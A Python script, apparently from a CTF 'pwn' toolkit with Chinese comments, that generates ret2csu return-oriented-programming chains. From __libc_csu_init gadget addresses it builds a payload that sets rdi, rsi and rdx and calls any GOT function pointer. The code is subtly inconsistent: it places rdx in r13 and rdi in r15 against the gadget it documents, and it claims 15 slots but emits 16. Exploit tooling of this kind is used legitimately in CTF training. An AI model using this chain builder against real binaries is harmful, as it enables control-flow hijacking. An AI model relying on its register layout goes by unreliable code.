#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2csu.py — ret2csu（__libc_csu_init 通用 gadget）调用链生成：控制 rdi/rsi/rdx 后调任意函数指针（CTFkit · Pwn 原创 · 第 20 轮）

没有 pop rdx 时，64 位 ELF 的 __libc_csu_init 尾部有一对通用 gadget：
  pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret   （--pop-gadget）
  mov rdx, r15; mov rsi, r14; mov edi, r13d; call qword [r12+rbx*8]   （--call-gadget）
标准链：pop_gadget + [0, 1, func_got, rdx, rsi, rdi] + call_gadget + [0,0,0,0,0,0]（跳过 call 后的 add rsp,8; pop×5 循环）+ 返回地址。
本工具按给定地址/参数输出 15 个 qword 槽位表（含每个槽位含义）与十六进制链。

用法示例：
    python scripts/pwn/ret2csu.py --pop-gadget 0x40123a --call-gadget 0x401220 --rdi 0x404060 --rsi 0x100 --rdx 8 --func-got 0x404018 --ret-target 0x401100
    python scripts/pwn/ret2csu.py --pop-gadget 0x40123a --call-gadget 0x401220 --rdi 0 --rsi 0 --rdx 0 --func-got 0x404018 --json
"""
import argparse
import json
import sys


def parse(v: str, what: str, default: int = 0):
    if v == "" or v is None:
        return default
    try:
        return int(v, 0)
    except ValueError:
        raise ValueError("%s 要是整数（十进制或 0x 十六进制），收到: %r" % (what, v))


def main():
    ap = argparse.ArgumentParser(description="ret2csu 调用链生成：pop rbx/rbp/r12/r13/r14/r15 + call [r12+rbx*8] 的 15 槽位表",
                                 epilog="示例: ret2csu.py --pop-gadget 0x40123a --call-gadget 0x401220 --rdi 0x404060 --rsi 0x100 --rdx 8 --func-got 0x404018 --json")
    ap.add_argument("--pop-gadget", required=True, help="pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret 地址")
    ap.add_argument("--call-gadget", required=True, help="mov rdx,r15; mov rsi,r14; mov edi,r13d; call [r12+rbx*8] 地址")
    ap.add_argument("--rdi", default="0", help="目标第一个参数 rdi（写入 r15）")
    ap.add_argument("--rsi", default="0", help="目标第二个参数 rsi（写入 r14）")
    ap.add_argument("--rdx", default="0", help="目标第三个参数 rdx（写入 r13）")
    ap.add_argument("--func-got", required=True, help="要调用的函数指针地址（GOT 条目地址；r12=它，rbx=0）")
    ap.add_argument("--ret-target", default="0", help="调用返回后的去向（如 main 地址；默认 0 = 会崩溃占位）")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()

    def fail(msg, code=2):
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return code

    try:
        pop = parse(a.pop_gadget, "--pop-gadget")
        call = parse(a.call_gadget, "--call-gadget")
        rdi = parse(a.rdi, "--rdi"); rsi = parse(a.rsi, "--rsi"); rdx = parse(a.rdx, "--rdx")
        got = parse(a.func_got, "--func-got"); rt = parse(a.ret_target, "--ret-target")
    except ValueError as e:
        return fail(str(e))
    for name, v in (("--pop-gadget", pop), ("--call-gadget", call), ("--func-got", got)):
        if v == 0:
            return fail("%s 不能为 0" % name)
    if rdi > 0xFFFFFFFF:
        return fail("--rdi 超过 32 位（mov edi, r13d 只写低 32 位，高位清零；要更大值换别的 gadget）")
    seq = [
        (pop, "pop gadget：开始装 6 个寄存器"),
        (0, "rbx = 0（[r12+rbx*8] 索引）"),
        (1, "rbp = 1（call 返回后 dec rbp 让循环只跑一次）"),
        (got, "r12 = 函数指针地址（call [r12+rbx*8]）"),
        (rdx, "r13 → rdx"),
        (rsi, "r14 → rsi"),
        (rdi, "r15 → rdi（低 32 位）"),
        (call, "call gadget：mov rdx,r15 / mov rsi,r14 / mov edi,r13d / call [r12]"),
        (0, "返回后 add rsp,8 吃掉这个槽位（padding）"),
        (0, "pop rbx"),
        (0, "pop rbp"),
        (0, "pop r12"),
        (0, "pop r13"),
        (0, "pop r14"),
        (0, "pop r15"),
        (rt, "ret 目标（调用返回后的去向）"),
    ]
    slots = [{"index": i, "value": "0x%x" % v, "what": w} for i, (v, w) in enumerate(seq)]
    chain_hex = b"".join(v.to_bytes(8, "little") for v, _ in seq).hex()
    log = ["[ret2csu] 链共 %d 个 qword（%d 字节）；目标调用 func(rdi=%s, rsi=%s, rdx=%s) @ %s" % (len(seq), len(seq) * 8, hex(rdi), hex(rsi), hex(rdx), hex(got))]
    for s in slots:
        log.append("  [%2d] %-12s %s" % (s["index"], s["value"], s["what"]))
    log.append("  chain hex: " + chain_hex[:128] + ("…" if len(chain_hex) > 128 else ""))
    payload = {"ok": True, "slots": slots, "count": len(seq), "size_bytes": len(seq) * 8, "chain_hex": chain_hex,
               "args": {"rdi": hex(rdi), "rsi": hex(rsi), "rdx": hex(rdx)}, "func_got": hex(got), "ret_target": hex(rt)}
    print(json.dumps(payload, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
    return 0


if __name__ == "__main__":
    sys.exit(main())